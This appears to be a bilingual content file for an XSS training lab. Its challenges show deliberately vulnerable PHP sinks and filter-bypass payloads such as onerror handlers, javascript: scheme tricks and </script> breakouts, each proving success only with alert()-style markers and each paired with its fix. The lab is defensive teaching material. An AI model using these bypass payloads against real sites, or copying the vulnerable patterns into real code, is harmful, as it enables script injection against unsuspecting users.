/* XSS Lab · contenido. Sesiones del concepto al nivel eWPT; cada reto trae su página vulnerable simulada (variante
   de usuario y de root), pistas por niveles, solución de referencia mínima, explicación, arreglo y prueba WSTG.
   Prueba de éxito: SOLO un marcador inofensivo (alert, print, confirm, prompt o solved()). Ningún reto lee, guarda
   ni envía cookies, credenciales, pulsaciones ni datos de sesión: el impacto se explica en prosa.
   Recurso del curso: payload-box/xss-payload-list. No se copia su lista (su repositorio no trae licencia); se enlaza en
   «Recursos» y la chuleta de payloads (cheat.js + cheat.txt) es de redacción propia. Las soluciones de referencia están
   escritas para este laboratorio. scripts/links.mjs comprueba que cada enlace responde. */
const L = (es, en) => ({ es, en });
const V = { none: {}, hover: { hover: 1 }, focus: { focus: 1, hover: 1 }, click: { click: 1, hover: 1 }, all: { hover: 1, focus: 1, click: 1 } };
const enc = s => encodeURIComponent(s);
const page = o => Object.assign({ site: "Tienda Aurora", path: "/", title: "Aurora", victim: V.all, body: "" }, o);
const jsq = s => String(s).replace(/\\/g, "\\\\").replace(/'/g, "\\'").replace(/</g, "\\x3c").replace(/\n/g, "\\n");  // cadena JS segura (lo usa el propio lab, no los retos)

/* Catálogo de recursos */
const RES = {
  pbox: { k: "src", s: "github.com", u: "https://github.com/payload-box/xss-payload-list", t: L("payload-box/xss-payload-list · recurso del curso", "payload-box/xss-payload-list · course resource") },
  owprev: { k: "doc", s: "cheatsheetseries.owasp.org", u: "https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html", t: L("OWASP: chuleta de prevención de XSS", "OWASP XSS Prevention Cheat Sheet") },
  owdom: { k: "doc", s: "cheatsheetseries.owasp.org", u: "https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html", t: L("OWASP: prevención de DOM XSS", "OWASP DOM-based XSS Prevention Cheat Sheet") },
  owcsp: { k: "doc", s: "cheatsheetseries.owasp.org", u: "https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html", t: L("OWASP: Content Security Policy", "OWASP Content Security Policy Cheat Sheet") },
  owxss: { k: "doc", s: "owasp.org", u: "https://owasp.org/www-community/attacks/xss/", t: L("OWASP: qué es Cross Site Scripting", "OWASP: Cross Site Scripting") },
  wstg: { k: "wstg", s: "wstg.owasp.org", u: "https://wstg.owasp.org/", t: L("OWASP Web Security Testing Guide (WSTG)", "OWASP Web Security Testing Guide (WSTG)") },
  psxss: { k: "course", s: "portswigger.net", u: "https://portswigger.net/web-security/cross-site-scripting", t: L("Web Security Academy: Cross-site scripting", "Web Security Academy: Cross-site scripting") },
  psrefl: { k: "course", s: "portswigger.net", u: "https://portswigger.net/web-security/cross-site-scripting/reflected", t: L("Academy: XSS reflejado", "Academy: reflected XSS") },
  psstored: { k: "course", s: "portswigger.net", u: "https://portswigger.net/web-security/cross-site-scripting/stored", t: L("Academy: XSS almacenado", "Academy: stored XSS") },
  psmsg: { k: "course", s: "portswigger.net", u: "https://portswigger.net/web-security/dom-based/controlling-the-web-message-source", t: L("Academy: mensajes web (postMessage) como fuente", "Academy: controlling the web message source") },
  psdom: { k: "course", s: "portswigger.net", u: "https://portswigger.net/web-security/cross-site-scripting/dom-based", t: L("Academy: XSS basado en DOM", "Academy: DOM-based XSS") },
  psctx: { k: "course", s: "portswigger.net", u: "https://portswigger.net/web-security/cross-site-scripting/contexts", t: L("Academy: contextos de XSS", "Academy: XSS contexts") },
  pscsp: { k: "course", s: "portswigger.net", u: "https://portswigger.net/web-security/cross-site-scripting/content-security-policy", t: L("Academy: CSP", "Academy: CSP") },
  psprev: { k: "course", s: "portswigger.net", u: "https://portswigger.net/web-security/cross-site-scripting/preventing", t: L("Academy: cómo prevenir XSS", "Academy: preventing XSS") },
  mdncsp: { k: "doc", s: "developer.mozilla.org", u: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP", t: L("MDN: Content Security Policy", "MDN: Content Security Policy") },
  mdntt: { k: "doc", s: "developer.mozilla.org", u: "https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API", t: L("MDN: Trusted Types", "MDN: Trusted Types") },
  mdnck: { k: "doc", s: "developer.mozilla.org", u: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Cookies", t: L("MDN: cookies y HttpOnly", "MDN: cookies and HttpOnly") },
  purify: { k: "tool", s: "github.com", u: "https://github.com/cure53/DOMPurify", t: L("DOMPurify (saneador de HTML)", "DOMPurify (HTML sanitiser)") },
  cspeval: { k: "tool", s: "csp-evaluator.withgoogle.com", u: "https://csp-evaluator.withgoogle.com/", t: L("CSP Evaluator de Google", "Google CSP Evaluator") },
  strict: { k: "doc", s: "web.dev", u: "https://web.dev/articles/strict-csp", t: L("web.dev: CSP estricta", "web.dev: strict CSP") },
  ewpt: { k: "course", s: "ine.com", u: "https://ine.com/security/certifications/ewpt-certification", t: L("Certificación eWPT de INE", "INE eWPT certification") },
};
const RES_CORE = ["pbox", "owprev", "wstg", "psxss"];   // los cuatro de referencia del curso, arriba en «Recursos»

/* Enlaces fijados a la WSTG v4.2 publicada (wstg.owasp.org/v4.2). Los de owasp.org/…/latest/ redirigen hoy a la portada:
   la guía «latest» se reestructuró y renumeró (CONF-12 → CONF-10, CLNT-11 → CLNT-10). CONF-12 no está en la v4.2 publicada,
   así que apunta al documento en GitHub en el último commit que lo tenía con ese ID. scripts/links.mjs detecta estas redirecciones. */
const WSTG_BASE = "https://wstg.owasp.org/v4.2/4-Web_Application_Security_Testing/";
const WSTG_GH = "https://github.com/OWASP/wstg/blob/a09737773c41f7fc30c550ddda03696a183ce2a0/document/4-Web_Application_Security_Testing/";
const WSTG_T = {
  "INPV-01": { n: L("Pruebas de XSS reflejado", "Testing for Reflected XSS"), u: WSTG_BASE + "07-Input_Validation_Testing/01-Testing_for_Reflected_Cross_Site_Scripting/" },
  "INPV-02": { n: L("Pruebas de XSS almacenado", "Testing for Stored XSS"), u: WSTG_BASE + "07-Input_Validation_Testing/02-Testing_for_Stored_Cross_Site_Scripting/" },
  "CLNT-01": { n: L("Pruebas de XSS basado en DOM", "Testing for DOM-based XSS"), u: WSTG_BASE + "11-Client-side_Testing/01-Testing_for_DOM-based_Cross_Site_Scripting/" },
  "CLNT-02": { n: L("Ejecución de JavaScript", "Testing for JavaScript Execution"), u: WSTG_BASE + "11-Client-side_Testing/02-Testing_for_JavaScript_Execution/" },
  "CLNT-03": { n: L("Inyección de HTML", "Testing for HTML Injection"), u: WSTG_BASE + "11-Client-side_Testing/03-Testing_for_HTML_Injection/" },
  "CLNT-11": { n: L("Pruebas de mensajería web (postMessage)", "Testing Web Messaging"), u: WSTG_BASE + "11-Client-side_Testing/11-Testing_Web_Messaging/" },
  "CONF-12": { n: L("Content Security Policy", "Testing for Content Security Policy"), u: WSTG_GH + "02-Configuration_and_Deployment_Management_Testing/12-Test_for_Content_Security_Policy.md" },
  "SESS-02": { n: L("Atributos de las cookies", "Testing for Cookies Attributes"), u: WSTG_BASE + "06-Session_Management_Testing/02-Testing_for_Cookies_Attributes/" },
};
const WSTG_CATS = [["INPV", L("Validación de entrada", "Input validation")], ["CLNT", L("Lado del cliente", "Client side")], ["CONF", L("Configuración", "Configuration")], ["SESS", L("Gestión de sesión", "Session management")]];

/* Chuleta de contextos: dónde cae tu entrada, qué la rompe y cómo se defiende. Texto propio. */
const CONTEXTS = [
  { id: "html", icon: "code", n: L("Cuerpo HTML", "HTML body"), ex: "<p>Hola, ENTRADA</p>", br: L("Abrir una etiqueta: < y >.", "Open a tag: < and >."), fx: L("Codificar & < > \" ' como entidades HTML.", "Encode & < > \" ' as HTML entities.") },
  { id: "rcdata", icon: "file-text", n: L("textarea y title (RCDATA)", "textarea and title (RCDATA)"), ex: "<textarea>ENTRADA</textarea>", br: L("Cerrar el elemento: </textarea>.", "Close the element: </textarea>."), fx: L("La misma codificación HTML: sin < no hay cierre.", "Same HTML encoding: no < means no closing tag.") },
  { id: "attr", icon: "sliders-horizontal", n: L("Atributo entre comillas", "Quoted attribute"), ex: "<input value=\"ENTRADA\">", br: L("La comilla que lo delimita; después, un evento o >.", "The delimiting quote; then an event or >."), fx: L("Codificar también \" y '; poner siempre comillas.", "Also encode \" and '; always quote attributes.") },
  { id: "url", icon: "link", n: L("URL (href, src, action)", "URL (href, src, action)"), ex: "<a href=\"ENTRADA\">", br: L("Un esquema peligroso: javascript:.", "A dangerous scheme: javascript:."), fx: L("Lista blanca de esquemas (https, mailto) y luego codificar.", "Allowlist schemes (https, mailto), then encode.") },
  { id: "js", icon: "braces", n: L("Cadena JavaScript", "JavaScript string"), ex: "<script>var q = 'ENTRADA'</script>", br: L("La comilla, la barra invertida o </script>.", "The quote, the backslash or </script>."), fx: L("Serializar con JSON y escapar < (\\u003c); mejor, datos en un atributo data-.", "Serialise with JSON and escape < (\\u003c); better, data in a data- attribute.") },
  { id: "tpl", icon: "braces", n: L("Plantilla JS (backticks)", "JS template literal"), ex: "var s = `Hola ENTRADA`", br: L("La interpolación ${…} o el backtick.", "Interpolation ${…} or the backtick."), fx: L("No construyas código con datos; pásalos como valores.", "Do not build code from data; pass it as values.") },
  { id: "dom", icon: "waypoints", n: L("Sumidero del DOM", "DOM sink"), ex: "el.innerHTML = location.hash", br: L("Cualquier HTML con evento: la fuente la controla el atacante.", "Any HTML with an event: the attacker controls the source."), fx: L("textContent, setAttribute seguro, DOMPurify o Trusted Types.", "textContent, safe setAttribute, DOMPurify or Trusted Types.") },
  { id: "eval", icon: "terminal", n: L("eval, setTimeout(cadena), Function", "eval, setTimeout(string), Function"), ex: "eval('x=\"' + dato + '\"')", br: L("Salir de la cadena con \" o \\\".", "Leave the string with \" or \\\"."), fx: L("No evalúes texto: usa funciones y JSON.parse.", "Never evaluate text: use functions and JSON.parse.") },
];

/* Objetivo por defecto de cada flag (los retos de defensa lo sustituyen). */
const GOAL = {
  u: L("Variante de usuario: consigue que la página ejecute alert(), print() o solved().", "User variant: make the page run alert(), print() or solved()."),
  r: L("Variante de root: lo mismo, con la defensa reforzada que ves en el código.", "Root variant: the same, against the hardened defence shown in the code."),
};

const SESSIONS = [
  /* ---------------- S01 ---------------- */
  { id: "s01", icon: "book-open", mins: 35, wstg: ["INPV-01", "CLNT-03"],
    title: L("Qué es XSS y tu primer payload", "What XSS is and your first payload"),
    goal: L("Entender por qué el navegador ejecuta lo que escribes y lanzar tu primera prueba en el cuerpo HTML.", "Understand why the browser runs what you type and fire your first proof in the HTML body."),
    theory: [
      L("Cross-Site Scripting (XSS) aparece cuando una web mete datos que controla el usuario en su HTML sin codificarlos para el contexto. El navegador no distingue tu texto del código de la web y lo ejecuta con el origen de la víctima.", "Cross-Site Scripting (XSS) happens when a site puts user-controlled data into its HTML without encoding it for the context. The browser cannot tell your text from the site's code and runs it with the victim's origin."),
      L("Hay tres familias: reflejado (el payload viaja en la petición y vuelve en la respuesta), almacenado (se guarda y lo sirve a otros) y basado en DOM (el propio JavaScript del cliente lleva una fuente a un sumidero).", "There are three families: reflected (the payload travels in the request and comes back in the response), stored (it is saved and served to others) and DOM-based (the client's own JavaScript carries a source into a sink)."),
      L("En una auditoría basta con demostrar la ejecución con algo inofensivo: alert(1), print() o, en este laboratorio, solved(). Nunca hace falta tocar datos reales para probar que existe.", "In an audit, proving execution with something harmless is enough: alert(1), print() or, in this lab, solved(). You never need to touch real data to prove it exists."),
      L("Por qué importa: con XSS el atacante actúa como la víctima dentro de la web (leer lo que ve, enviar formularios en su nombre, cambiar la página para un phishing creíble o secuestrar la sesión si la cookie no es HttpOnly). Aquí solo se explica; ningún reto lo practica.", "Why it matters: with XSS the attacker acts as the victim inside the site (reading what they see, submitting forms on their behalf, rewriting the page for convincing phishing, or hijacking the session if the cookie is not HttpOnly). It is only explained here; no challenge practises it."),
    ],
    res: ["owxss", "psxss", "psrefl", "pbox"],
    ch: [
      { id: "s01-buscar", kind: "reflected", ctx: "html", lvl: 1, wstg: "INPV-01",
        t: L("El buscador que repite lo que escribes", "The search box that echoes you"),
        brief: L("La tienda pinta tu búsqueda dentro de un <h2> de resultados.", "The shop prints your query inside a results <h2>."),
        field: { label: L("Parámetro q de /buscar", "q parameter of /search"), ph: "zapatillas", where: "param", name: "q" },
        code: {
          u: "<h2>Resultados para: <?= $_GET['q'] ?></h2>",
          r: "$q = preg_replace('#</?script[^>]*>#i', '', $_GET['q']);\n?><h2>Resultados para: <?= $q ?></h2>",
        },
        build: (P, k) => {
          const q = k === "r" ? F.stripScriptCI(P) : P;
          return page({ path: "/buscar?q=" + enc(P), body: `<h1>Buscador</h1><div class="box"><h2>Resultados para: ${q}</h2><p class="muted">0 productos.</p></div>` });
        },
        hints: [
          L("Escribe <b>hola</b>. Si sale en negrita, tu texto se interpreta como HTML.", "Type <b>hi</b>. If it shows in bold, your text is parsed as HTML."),
          L("Usuario: una etiqueta <script> con alert dentro basta.", "User: a <script> tag with alert inside is enough."),
          L("Root: borran <script>, pero no las demás etiquetas. Una imagen que falla al cargar dispara onerror.", "Root: they strip <script>, but not other tags. An image that fails to load fires onerror."),
        ],
        ref: { u: "<script>alert(1)</script>", r: "<img src=x onerror=alert(1)>" },
        why: L("El servidor concatena la entrada en el HTML. Borrar <script> no sirve: hay decenas de etiquetas con eventos que ejecutan código.", "The server concatenates the input into the HTML. Removing <script> does not help: dozens of tags have events that run code."),
        fix: L("Codifica la salida para HTML: htmlspecialchars($q, ENT_QUOTES, 'UTF-8') o una plantilla con escape automático (Twig, Jinja2, React). Las listas negras de etiquetas siempre se quedan cortas.", "Encode the output for HTML: htmlspecialchars($q, ENT_QUOTES, 'UTF-8') or an auto-escaping template (Twig, Jinja2, React). Tag blocklists always fall short."),
      },
      { id: "s01-contacto", kind: "reflected", ctx: "rcdata", lvl: 1, wstg: "INPV-01",
        t: L("El mensaje que vuelve en un textarea", "The message that comes back in a textarea"),
        brief: L("Si el formulario de contacto falla, te devuelve tu mensaje dentro de un <textarea>. Ahí las etiquetas no se interpretan… hasta que lo cierras.", "If the contact form fails, it returns your message inside a <textarea>. Tags are not parsed there… until you close it."),
        field: { label: L("Campo mensaje (POST /contacto)", "message field (POST /contact)"), ph: "Hola, quería preguntar…", where: "form", name: "mensaje" },
        code: {
          u: "<textarea name=\"mensaje\"><?= $_POST['mensaje'] ?></textarea>",
          r: "$m = str_replace('</textarea>', '', $_POST['mensaje']);\n?><textarea name=\"mensaje\"><?= $m ?></textarea>",
        },
        build: (P, k) => {
          const m = k === "r" ? P.split("</textarea>").join("") : P;
          return page({ path: "/contacto", body: `<h1>Contacto</h1><div class="box"><p class="muted">No hemos podido enviar tu mensaje. Revísalo:</p><textarea name="mensaje" rows="4">${m}</textarea></div>` });
        },
        hints: [
          L("Prueba <script>alert(1)</script> tal cual: sale como texto. ¿Por qué?", "Try <script>alert(1)</script> as is: it shows as text. Why?"),
          L("Usuario: cierra primero el textarea con </textarea> y luego mete tu etiqueta.", "User: close the textarea first with </textarea>, then add your tag."),
          L("Root: el filtro busca «</textarea>» en minúsculas. Las etiquetas HTML no distinguen mayúsculas.", "Root: the filter looks for «</textarea>» in lowercase. HTML tags are case-insensitive."),
        ],
        ref: { u: "</textarea><script>alert(1)</script>", r: "</TEXTAREA><script>alert(1)</script>" },
        why: L("textarea y title son RCDATA: dentro no hay etiquetas, pero su cierre sí se reconoce, y sin importar mayúsculas.", "textarea and title are RCDATA: no tags inside, but their closing tag is recognised, in any case."),
        fix: L("La misma codificación HTML del reto anterior: si < sale como &lt;, nadie puede cerrar el textarea. Nunca filtres cadenas concretas.", "The same HTML encoding as the previous challenge: if < becomes &lt;, nobody can close the textarea. Never filter specific strings."),
      },
    ]},

  /* ---------------- S02 ---------------- */
  { id: "s02", icon: "sliders-horizontal", mins: 55, wstg: ["INPV-01", "CLNT-03"],
    title: L("Contextos: atributos y URL", "Contexts: attributes and URLs"),
    goal: L("Romper un atributo con comillas dobles, con comillas simples, sin comillas y un href con entidades.", "Break a double-quoted attribute, a single-quoted one, an unquoted one and an href with entities."),
    theory: [
      L("El contexto decide el payload. Antes de probar nada, mira en el código fuente dónde cae tu entrada: entre etiquetas, dentro de un atributo, en una URL o dentro de un script.", "Context decides the payload. Before testing anything, look in the page source for where your input lands: between tags, inside an attribute, in a URL or inside a script."),
      L("Dentro de un atributo no necesitas < ni >: te basta con la comilla que lo delimita y un manejador de evento (onfocus, onmouseover…). Por eso codificar solo < y > no protege atributos.", "Inside an attribute you need neither < nor >: the delimiting quote plus an event handler (onfocus, onmouseover…) is enough. That is why encoding only < and > does not protect attributes."),
      L("En href y src manda el esquema: javascript: ejecuta código al hacer clic aunque todo esté bien codificado. La defensa es una lista blanca de esquemas.", "In href and src the scheme rules: javascript: runs code on click even when everything is properly encoded. The defence is a scheme allowlist."),
      L("En este laboratorio una «víctima» simulada pasa el ratón, enfoca los campos y pulsa los enlaces de la página tras cargarla, como haría una persona.", "In this lab a simulated «victim» hovers, focuses fields and clicks the page's links after it loads, as a person would."),
    ],
    res: ["psctx", "owprev", "pbox"],
    ch: [
      { id: "s02-valor", kind: "reflected", ctx: "attr", lvl: 2, wstg: "INPV-01",
        t: L("Tu nombre en value=\"…\"", "Your name in value=\"…\""),
        brief: L("El perfil rellena un campo con tu nombre: <input value=\"…\">.", "The profile prefills a field with your name: <input value=\"…\">."),
        field: { label: L("Parámetro nombre de /perfil", "nombre parameter of /profile"), ph: "Ana", where: "param", name: "nombre" },
        code: {
          u: "<input name=\"nombre\" value=\"<?= $_GET['nombre'] ?>\">",
          r: "// solo codifica < > &\n$n = str_replace(['&','<','>'], ['&amp;','&lt;','&gt;'], $_GET['nombre']);\n?><input name=\"nombre\" value=\"<?= $n ?>\">",
        },
        build: (P, k) => page({ path: "/perfil?nombre=" + enc(P), body: `<h1>Perfil</h1><div class="box"><label>Nombre <input name="nombre" value="${k === "r" ? F.angles(P) : P}"></label></div>` }),
        hints: [
          L("Mira el código: tu entrada vive entre comillas dobles.", "Look at the code: your input lives between double quotes."),
          L("Usuario: cierra la comilla y el input con \"> y añade tu etiqueta.", "User: close the quote and the input with \"> and add your tag."),
          L("Root: sin < ni >, quédate dentro de la etiqueta. Cierra la comilla y añade un evento como onfocus (la víctima enfoca el campo).", "Root: with no < or >, stay inside the tag. Close the quote and add an event such as onfocus (the victim focuses the field)."),
        ],
        ref: { u: "\"><script>alert(1)</script>", r: "\" onfocus=alert(1) x=\"" },
        why: L("Codificar < y > no basta en un atributo: la comilla doble termina el valor y lo que sigue se lee como atributos nuevos.", "Encoding < and > is not enough in an attribute: the double quote ends the value and what follows is read as new attributes."),
        fix: L("Codifica también las comillas (ENT_QUOTES) y pon siempre comillas a los atributos. En plantillas modernas, el escape automático de atributos lo hace por ti.", "Also encode quotes (ENT_QUOTES) and always quote attributes. Modern templates' attribute auto-escaping does it for you."),
      },
      { id: "s02-titulo", kind: "reflected", ctx: "attr", lvl: 2, wstg: "INPV-01",
        t: L("Comillas simples en title='…'", "Single quotes in title='…'"),
        brief: L("Un enlace del directorio usa tu alias como tooltip: <a title='…'>.", "A directory link uses your alias as a tooltip: <a title='…'>."),
        field: { label: L("Parámetro alias de /directorio", "alias parameter of /directory"), ph: "ana_dev", where: "param", name: "alias" },
        code: {
          u: "<a href=\"/u/ana\" title='<?= $_GET['alias'] ?>'>Ana</a>",
          r: "// ENT_COMPAT: codifica \" < > & pero NO la comilla simple\n$a = htmlspecialchars($_GET['alias'], ENT_COMPAT);\n?><a href=\"/u/ana\" title='<?= $a ?>'>Ana</a>",
        },
        build: (P, k) => page({ path: "/directorio?alias=" + enc(P), body: `<h1>Directorio</h1><div class="box"><p>Miembro destacado: <a href="/u/ana" title='${k === "r" ? F.noDq(P) : P}'>Ana</a></p></div>` }),
        hints: [
          L("Aquí la comilla que manda es la simple.", "Here the quote that matters is the single one."),
          L("Usuario: '> cierra el atributo y la etiqueta.", "User: '> closes the attribute and the tag."),
          L("Root: < y \" salen codificados, ' no. Cierra con ' y añade onmouseover (la víctima pasa el ratón).", "Root: < and \" are encoded, ' is not. Close with ' and add onmouseover (the victim hovers)."),
        ],
        ref: { u: "'><script>alert(1)</script>", r: "' onmouseover=alert(1) x='" },
        why: L("htmlspecialchars sin ENT_QUOTES deja pasar la comilla simple (por defecto hasta PHP 8.1). En un atributo con comillas simples eso es suficiente para inyectar eventos.", "htmlspecialchars without ENT_QUOTES lets the single quote through (the default until PHP 8.1). In a single-quoted attribute that is enough to inject events."),
        fix: L("htmlspecialchars($a, ENT_QUOTES | ENT_HTML5, 'UTF-8'): codifica ' como &#039;. Comprueba la versión de PHP y los valores por defecto de tu framework.", "htmlspecialchars($a, ENT_QUOTES | ENT_HTML5, 'UTF-8'): encodes ' as &#039;. Check your PHP version and framework defaults."),
      },
      { id: "s02-web", kind: "reflected", ctx: "url", lvl: 2, wstg: "INPV-01",
        t: L("«Mi web» en un href", "«My website» in an href"),
        brief: L("La tarjeta del autor enlaza a la web que indicas. Todo se codifica bien… para HTML.", "The author card links to the website you give. Everything is encoded properly… for HTML."),
        field: { label: L("Parámetro web de /autor", "web parameter of /author"), ph: "https://ana.dev", where: "param", name: "web" },
        code: {
          u: "<a href=\"<?= htmlspecialchars($_GET['web'], ENT_QUOTES) ?>\">Mi web</a>",
          r: "$w = str_ireplace('javascript:', '', $_GET['web']);   // una sola pasada\n?><a href=\"<?= htmlspecialchars($w, ENT_QUOTES) ?>\">Mi web</a>",
        },
        build: (P, k) => page({ path: "/autor?web=" + enc(P), body: `<h1>Autor</h1><div class="box"><p>Ana escribe sobre seguridad web.</p><p><a href="${F.html(k === "r" ? F.noJsOnce(P) : P)}">Mi web</a></p></div>` }),
        hints: [
          L("No necesitas salir del atributo: el valor ya es una URL que la víctima pulsará.", "You do not need to leave the attribute: the value is already a URL the victim will click."),
          L("Usuario: el esquema javascript: ejecuta lo que va detrás al pulsar el enlace.", "User: the javascript: scheme runs what follows when the link is clicked."),
          L("Root: borran «javascript:» una sola vez. ¿Qué queda si lo escondes dentro de sí mismo?", "Root: they remove «javascript:» only once. What is left if you hide it inside itself?"),
        ],
        ref: { u: "javascript:alert(1)", r: "javajavascript:script:alert(1)" },
        why: L("La codificación HTML no cambia el esquema. Y un filtro de una sola pasada se rearma: al borrar la palabra del medio, las mitades se juntan.", "HTML encoding does not change the scheme. And a single-pass filter re-arms itself: removing the middle word joins the halves."),
        fix: L("Valida con una lista blanca de esquemas tras parsear la URL (new URL(web).protocol en https:, http:, mailto:) y después codifica. Nunca limpies cadenas para «arreglarlas».", "Validate with a scheme allowlist after parsing the URL (new URL(web).protocol in https:, http:, mailto:), then encode. Never clean strings to «repair» them."),
      },
      { id: "s02-sincomillas", kind: "reflected", ctx: "attr", lvl: 2, wstg: "INPV-01",
        t: L("El atributo sin comillas", "The unquoted attribute"),
        brief: L("El catálogo guarda tu búsqueda en un campo con value=… y sin comillas.", "The catalogue keeps your search in a field with value=… and no quotes."),
        field: { label: L("Parámetro q de /catalogo", "q parameter of /catalog"), ph: "mochila", where: "param", name: "q" },
        code: {
          u: "<input name=\"q\" value=<?= htmlspecialchars($_GET['q']) ?>>",
          r: "$q = preg_replace('/\\s+/', '', $_GET['q']);   // fuera los espacios, nada más\n?><input name=\"q\" value=<?= $q ?>>",
        },
        build: (P, k) => page({ path: "/catalogo?q=" + enc(P), body: `<h1>Catálogo</h1><div class="box"><label>Buscar <input name="q" value=${k === "r" ? F.noSpaces(P) : F.html(P)}></label></div>` }),
        hints: [
          L("Mira el código: value= no lleva comillas. ¿Qué termina un valor sin comillas?", "Look at the code: value= has no quotes. What ends an unquoted value?"),
          L("Usuario: un espacio. Desde ahí escribes atributos nuevos: onfocus junto con autofocus, o un evento de ratón.", "User: a space. From there you write new attributes: onfocus together with autofocus, or a mouse event."),
          L("Root: sin espacios, pero > sigue pasando. Cierra la etiqueta y abre otra que no necesite espacio: <svg/onload=…>.", "Root: no spaces, but > still gets through. Close the tag and open another that needs no space: <svg/onload=…>."),
        ],
        ref: { u: "x onfocus=alert(1) autofocus", r: "x><svg/onload=alert(1)>" },
        why: L("Sin comillas, el valor acaba en cualquier espacio o en >. Codificar las comillas no sirve de nada si no hay comillas, y borrar los espacios no impide cerrar la etiqueta con >.", "Without quotes, the value ends at any space or at >. Encoding quotes is pointless when there are none, and stripping spaces does not stop you closing the tag with >."),
        fix: L("Pon siempre comillas en los atributos y codifica con htmlspecialchars(ENT_QUOTES). Con las comillas puestas, la única forma de salir del valor es la propia comilla, que ya está codificada.", "Always quote attributes and encode with htmlspecialchars(ENT_QUOTES). With quotes in place, the only way out of the value is the quote itself, which is already encoded."),
      },
      { id: "s02-entidades", kind: "reflected", ctx: "url", lvl: 2, wstg: "INPV-01",
        t: L("El filtro de javascript: que no decodifica", "The javascript: filter that does not decode"),
        brief: L("La web del autor rechaza «javascript:»… mirando el texto tal como llega.", "The author's site rejects «javascript:»… looking at the text as it arrives."),
        field: { label: L("Parámetro web de /colaborador", "web parameter of /contributor"), ph: "https://ana.dev", where: "param", name: "web" },
        code: {
          u: "$w = preg_replace('/javascript:/i', '#', $_GET['web']);\n?><a href=\"<?= str_replace('\"', '&quot;', $w) ?>\">Web</a>",
          r: "$w = preg_replace('/javascript:|&#/i', '#', $_GET['web']);   // y las entidades numéricas\n?><a href=\"<?= str_replace('\"', '&quot;', $w) ?>\">Web</a>",
        },
        build: (P, k) => page({ path: "/colaborador?web=" + enc(P), body: `<h1>Colaborador</h1><div class="box"><p>Ana escribe sobre seguridad web.</p><p><a href="${(k === "r" ? P.replace(/javascript:|&#/gi, "#") : P.replace(/javascript:/gi, "#")).replace(/"/g, "&quot;")}">Su web</a></p></div>` }),
        hints: [
          L("El filtro compara el texto sin decodificar. El navegador, en cambio, decodifica las entidades del atributo antes de mirar el esquema.", "The filter compares the raw text. The browser, however, decodes the attribute's entities before looking at the scheme."),
          L("Usuario: el navegador ignora tabuladores y saltos de línea dentro de un esquema. Escribe un tabulador como entidad en medio de «javascript».", "User: the browser ignores tabs and newlines inside a scheme. Write a tab as an entity in the middle of «javascript»."),
          L("Root: ahora &# está vetado. Las entidades con nombre existen: &Tab; es un tabulador y &NewLine; un salto de línea.", "Root: &# is now banned. Named entities exist: &Tab; is a tab and &NewLine; a line break."),
        ],
        ref: { u: "java&#9;script:alert(1)", r: "java&Tab;script:alert(1)" },
        why: L("El filtro y el navegador no ven lo mismo: uno mira texto y el otro decodifica entidades y quita tabuladores. Cada vez que un filtro valida una forma y el navegador usa otra, hay un hueco.", "The filter and the browser do not see the same thing: one looks at text, the other decodes entities and strips tabs. Whenever a filter validates one form and the browser uses another, there is a gap."),
        fix: L("Valida con un analizador de URL real (new URL) y una lista blanca de esquemas (https:, http:, mailto:) sobre el valor ya decodificado, y codifica después con htmlspecialchars.", "Validate with a real URL parser (new URL) and an allowlist of schemes (https:, http:, mailto:) on the decoded value, then encode with htmlspecialchars."),
      },
    ]},

  /* ---------------- S03 ---------------- */
  { id: "s03", icon: "braces", mins: 45, wstg: ["INPV-01", "CLNT-02"],
    title: L("Contexto JavaScript", "JavaScript context"),
    goal: L("Salir de una cadena JS y de una plantilla con backticks.", "Escape a JS string and a backtick template."),
    theory: [
      L("Cuando tu entrada acaba dentro de un <script>, ya estás en código: solo tienes que terminar la cadena y escribir otra sentencia. ';alert(1)// es el ejemplo de manual.", "When your input lands inside a <script>, you are already in code: just end the string and write another statement. ';alert(1)// is the textbook case."),
      L("Escapar las comillas no basta: el analizador HTML corta el script al ver </script>, aunque esté dentro de una cadena. Ese cierre llega antes que el JavaScript.", "Escaping quotes is not enough: the HTML parser ends the script at </script>, even inside a string. That cut happens before JavaScript runs."),
      L("En las plantillas con backticks, ${…} evalúa una expresión. Bloquear palabras como alert no sirve: hay muchas formas de llamar a una función.", "In backtick templates, ${…} evaluates an expression. Blocking words like alert does not help: there are many ways to call a function."),
    ],
    res: ["psctx", "owprev"],
    ch: [
      { id: "s03-cadena", kind: "reflected", ctx: "js", lvl: 2, wstg: "INPV-01",
        t: L("La búsqueda en var q = '…'", "The query in var q = '…'"),
        brief: L("La página guarda tu búsqueda en una variable JavaScript para la analítica.", "The page stores your query in a JavaScript variable for analytics."),
        field: { label: L("Parámetro q de /ofertas", "q parameter of /deals"), ph: "auriculares", where: "param", name: "q" },
        code: {
          u: "<script>var q = '<?= $_GET['q'] ?>'; mostrar(q);</script>",
          r: "<script>var q = '<?= addslashes($_GET['q']) ?>'; mostrar(q);</script>\n// addslashes escapa ' \" y \\ … pero no < ni >",
        },
        build: (P, k) => page({ path: "/ofertas?q=" + enc(P), body: `<h1>Ofertas</h1><div class="box"><p>Buscando: <b id="t"></b></p></div><script>function mostrar(v){document.getElementById('t').textContent=v}</script><script>var q = '${k === "r" ? F.jsEsc(P) : P}'; mostrar(q);<\/script>` }),
        hints: [
          L("Estás dentro de una cadena con comillas simples, dentro de un script.", "You are inside a single-quoted string, inside a script."),
          L("Usuario: cierra la cadena, separa con ; y comenta el resto con //.", "User: close the string, separate with ; and comment out the rest with //."),
          L("Root: no puedes cerrar la cadena, pero puedes cerrar el <script> entero y abrir otro.", "Root: you cannot close the string, but you can close the whole <script> and open another."),
        ],
        ref: { u: "';alert(1)//", r: "</script><script>alert(1)</script>" },
        why: L("El navegador primero trocea el HTML y solo después ejecuta JavaScript. </script> dentro de una cadena sigue cerrando el bloque.", "The browser tokenises HTML first and only then runs JavaScript. </script> inside a string still closes the block."),
        fix: L("No imprimas datos en código. Ponlos en un atributo data- codificado o en <script type=\"application/json\"> con < escapado (\\u003c) y léelos con JSON.parse.", "Do not print data into code. Put it in an encoded data- attribute or in <script type=\"application/json\"> with < escaped (\\u003c) and read it with JSON.parse."),
      },
